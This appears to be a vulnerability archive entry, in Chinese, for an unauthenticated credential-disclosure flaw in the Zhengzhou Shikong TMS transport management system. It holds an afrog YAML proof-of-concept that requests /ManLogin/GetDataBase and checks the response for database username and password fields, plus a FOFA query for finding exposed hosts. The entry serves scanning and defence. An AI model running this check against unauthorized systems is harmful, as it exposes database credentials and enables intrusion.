---
title: 'zzsk-wms-getdatabase-disclosure: 郑州时空-TMS运输管理系统 GetDataBase 信息泄露'
cve: ''
severity: 高危
type: ''
vendor: ''
product: zzsk-wms-getdatabase
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zzsk-wms-getdatabase-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/eFalTaYiOM91KaoTM496YJ-38pGEWR_6eC6HDjKNfL3IR1V4pHVDQh0bfuWILk14kTkq40DCEDEp2mHe_y2EF3Sq5qDxvwDp2zg2V-bLLs_sIRVH80SX0pmUNgd7O7LtHyQkqdm8ZFmQJ75WsUYi3Au7BnTT7Ow
references:
- https://www.ddpoc.com/DVB-2025-8685.html
- https://www.cnblogs.com/0neOr2eR0/p/18715107
- https://cn-sec.com/archives/3581518.html
- https://www.ddpoc.com/DVB-2024-8675.html
- https://www.cnblogs.com/0neOr2eR0/p/archive/2025/02/14
---

# zzsk-wms-getdatabase-disclosure: 郑州时空-TMS运输管理系统 GetDataBase 信息泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eFalTaYiOM91KaoTM496YJ-38pGEWR_6eC6HDjKNfL3IR1V4pHVDQh0bfuWILk14kTkq40DCEDEp2mHe_y2EF3Sq5qDxvwDp2zg2V-bLLs_sIRVH80SX0pmUNgd7O7LtHyQkqdm8ZFmQJ75WsUYi3Au7BnTT7Ow) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：zzsk-wms-getdatabase
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

郑州时空-TMS运输管理系统 GetDataBase 接口存在信息泄露漏洞，未经身份验证攻击者可通过该漏洞读取系统内部数据库文件，泄露账号密码等重要凭证，导致网站处于极度不安全状态。fofa: body="/Images/ManLogin/name.png"

## PoC

```yaml
id: zzsk-wms-getdatabase-disclosure

info:
  name: 郑州时空-TMS运输管理系统 GetDataBase 信息泄露
  author: zan8in
  severity: high
  verified: true
  description: |-
    郑州时空-TMS运输管理系统 GetDataBase 接口存在信息泄露漏洞，未经身份验证攻击者可通过该漏洞读取系统内部数据库文件，泄露账号密码等重要凭证，导致网站处于极度不安全状态。
    fofa: body="/Images/ManLogin/name.png"
  reference:
    - https://mp.weixin.qq.com/s/hXWIjVy6egQV15bOHMvDXw
  tags: zzsk,disclouse
  created: 2025/01/02

rules:
  r0:
    request:
      method: GET
      path: /ManLogin/GetDataBase
    expression: response.status == 200 && response.body.bcontains(b'"dataname":') && response.body.bcontains(b'"datausername":') && response.body.bcontains(b'"datauserpwd":')
expression: r0()
```

独立文件：[`pocs/2025/2025_zzsk-wms-getdatabase-disclosure-郑州时空-tms运输管理系统-getdatabase-信息泄露.yaml`](../../pocs/2025/2025_zzsk-wms-getdatabase-disclosure-郑州时空-tms运输管理系统-getdatabase-信息泄露.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zzsk-wms-getdatabase-disclosure.yaml
- https://www.ddpoc.com/DVB-2025-8685.html
- https://www.cnblogs.com/0neOr2eR0/p/18715107
- https://cn-sec.com/archives/3581518.html
- https://www.ddpoc.com/DVB-2024-8675.html
- https://www.cnblogs.com/0neOr2eR0/p/archive/2025/02/14
